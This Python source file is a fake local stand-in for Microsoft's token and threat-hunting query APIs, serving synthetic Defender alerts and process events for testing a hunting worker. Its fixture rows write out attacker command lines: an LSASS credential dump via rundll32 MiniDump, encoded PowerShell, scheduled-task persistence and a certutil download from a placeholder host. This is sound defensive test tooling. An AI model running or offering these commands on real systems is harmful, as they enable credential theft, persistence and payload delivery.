"""A fake security platform API for local work: Entra's client-credentials sign-in and Graph's runHuntingQuery, in
the shapes app/hunting/defender.py speaks, over synthetic Defender XDR rows (assistant authoring decision 25).

Run it from api/ with `uv run uvicorn stand_ins.security_api:app --port 8100` and point the worker at it:

    HUNTING_DEFENDER_TENANT_ID=local-tenant
    HUNTING_DEFENDER_CLIENT_ID=local-hunting-client
    HUNTING_DEFENDER_CLIENT_SECRET=local-hunting-secret
    HUNTING_DEFENDER_GRAPH_URL=http://127.0.0.1:8100
    HUNTING_DEFENDER_LOGIN_URL=http://127.0.0.1:8100

It does not evaluate KQL. A query answers with the rows of the table its last statement starts with, inside the
request's Timespan, cut by the final `| take N`; everything between is ignored, so the answer is right in shape and
wrong in content. Assistant authoring 7.4 puts the Kusto emulator behind it. Two comments in a query make it fail
as Graph does: `// fake: throttle` (HTTP 429) and `// fake: refuse` (HTTP 400). Not part of the application or its
image.
"""

import os
import re
import secrets
import time
from datetime import UTC, datetime, timedelta
from typing import Annotated, Any
from urllib.parse import parse_qs

from fastapi import FastAPI, Header, Request
from fastapi.responses import JSONResponse

CLIENT_ID = os.environ.get("FAKE_SECURITY_CLIENT_ID", "local-hunting-client")
CLIENT_SECRET = os.environ.get("FAKE_SECURITY_CLIENT_SECRET", "local-hunting-secret")
TOKEN_SECONDS = 3600

app = FastAPI(title="Fake security platform API", docs_url=None, redoc_url=None)
_tokens: dict[str, float] = {}  # access token -> monotonic expiry


def _table(now: datetime) -> dict[str, list[dict[str, Any]]]:
    """Synthetic rows, dated relative to now so a lookback means something. Names and hosts are invented."""
    def at(hours: float) -> str:
        return (now - timedelta(hours=hours)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")

    alerts = [
        ("da0001", "Suspicious PowerShell command line", "High", "Execution", 2, '["T1059.001"]'),
        ("da0002", "Credential dumping from LSASS memory", "High", "CredentialAccess", 5, '["T1003.001"]'),
        ("da0003", "Unusual sign-in from a new country", "Medium", "InitialAccess", 20, '["T1078"]'),
        ("da0004", "Scheduled task created for persistence", "Medium", "Persistence", 30, '["T1053.005"]'),
        ("da0005", "Known hacktool downloaded", "Low", "Execution", 100, "[]"),
        ("da0006", "Phishing email delivered to a mailbox", "Informational", "InitialAccess", 400, '["T1566"]'),
    ]
    processes = [
        ("ws-fin-07", "powershell.exe", "powershell -enc SQBFAFgA", "explorer.exe", 1),
        ("ws-fin-07", "rundll32.exe", "rundll32.exe comsvcs.dll, MiniDump 624 lsass.dmp full", "cmd.exe", 4),
        ("srv-app-02", "schtasks.exe", "schtasks /create /tn Updater /tr C:\\Users\\Public\\u.exe /sc onlogon",
         "cmd.exe", 29),
        ("ws-hr-11", "certutil.exe", "certutil -urlcache -split -f http://example.invalid/t.exe t.exe",
         "powershell.exe", 99),
    ]
    return {
        "AlertInfo": [{"Timestamp": at(hours), "AlertId": alert_id, "Title": title, "Category": category,
                       "Severity": severity, "ServiceSource": "Microsoft Defender for Endpoint",
                       "DetectionSource": "EDR", "AttackTechniques": techniques}
                      for alert_id, title, severity, category, hours, techniques in alerts],
        "DeviceProcessEvents": [{"Timestamp": at(hours), "DeviceName": device, "ActionType": "ProcessCreated",
                                 "FileName": name, "ProcessCommandLine": command,
                                 "InitiatingProcessFileName": parent, "AccountName": "user1"}
                                for device, name, command, parent, hours in processes],
    }


def _error(status: int, code: str, message: str, **headers: str) -> JSONResponse:
    return JSONResponse({"error": {"code": code, "message": message}}, status_code=status, headers=headers)


@app.post("/{tenant}/oauth2/v2.0/token")
async def token(tenant: str, request: Request) -> JSONResponse:
    form = {key: values[0] for key, values in parse_qs((await request.body()).decode()).items()}
    grant_type, client_id = form.get("grant_type", ""), form.get("client_id", "")
    client_secret, scope = form.get("client_secret", ""), form.get("scope", "")
    if grant_type != "client_credentials" or not scope.endswith("/.default"):
        return JSONResponse({"error": "invalid_request", "error_codes": [900144]}, status_code=400)
    if not (secrets.compare_digest(client_id, CLIENT_ID) and secrets.compare_digest(client_secret, CLIENT_SECRET)):
        return JSONResponse({"error": "invalid_client", "error_codes": [7000215]}, status_code=401)
    issued = secrets.token_urlsafe(32)
    _tokens[issued] = time.monotonic() + TOKEN_SECONDS
    return JSONResponse({"token_type": "Bearer", "expires_in": TOKEN_SECONDS, "access_token": issued})


_DURATION = re.compile(r"P(?:(\d+)D)?(?:T(?:(\d+)H)?(?:(\d+)M)?)?")
_TAKE = re.compile(r"\|\s*take\s+(\d+)\s*$")


@app.post("/v1.0/security/runHuntingQuery")
def run_hunting_query(body: dict[str, Any], authorization: Annotated[str | None, Header()] = None) -> JSONResponse:
    bearer = (authorization or "").removeprefix("Bearer ")
    if _tokens.get(bearer, 0) < time.monotonic():
        return _error(401, "InvalidAuthenticationToken", "Access token is empty or invalid.")
    query, timespan = body.get("Query"), body.get("Timespan", "P30D")
    duration = _DURATION.fullmatch(timespan) if isinstance(timespan, str) else None
    if not isinstance(query, str) or not query.strip() or duration is None or not any(duration.groups()):
        return _error(400, "BadRequest", "Query is required and Timespan must be an ISO 8601 duration.")
    if "// fake: throttle" in query:
        return _error(429, "TooManyRequests", "Hunting query quota reached (fake).", **{"Retry-After": "30"})
    if "// fake: refuse" in query:
        return _error(400, "BadRequest", "Query could not be parsed at 'fake' on line [1,0] (fake).")

    code = re.sub(r"//[^\n]*", "", query)
    head = re.match(r"\s*([A-Za-z_]\w*)", code.split(";")[-1])
    now = datetime.now(UTC)
    tables = _table(now)
    if head is None or head.group(1) not in tables:
        name = head.group(1) if head else ""
        return _error(400, "BadRequest", f"Failed to resolve table expression named '{name}' (the fake knows "
                                         f"{', '.join(tables)}).")
    days, hours, minutes = (int(part or 0) for part in duration.groups())
    since = now - timedelta(days=days, hours=hours, minutes=minutes)
    rows = [row for row in tables[head.group(1)] if row["Timestamp"] >= since.strftime("%Y-%m-%dT%H:%M:%S.%fZ")]
    take = _TAKE.search(code.rstrip())
    if take:
        rows = rows[: int(take.group(1))]
    types = {str: "String", int: "Int64"}
    schema = [{"name": name, "type": "DateTime" if name == "Timestamp" else types.get(type(value), "Object")}
              for name, value in (tables[head.group(1)][0].items())]
    return JSONResponse({"@odata.context": "fake", "schema": schema, "results": rows})
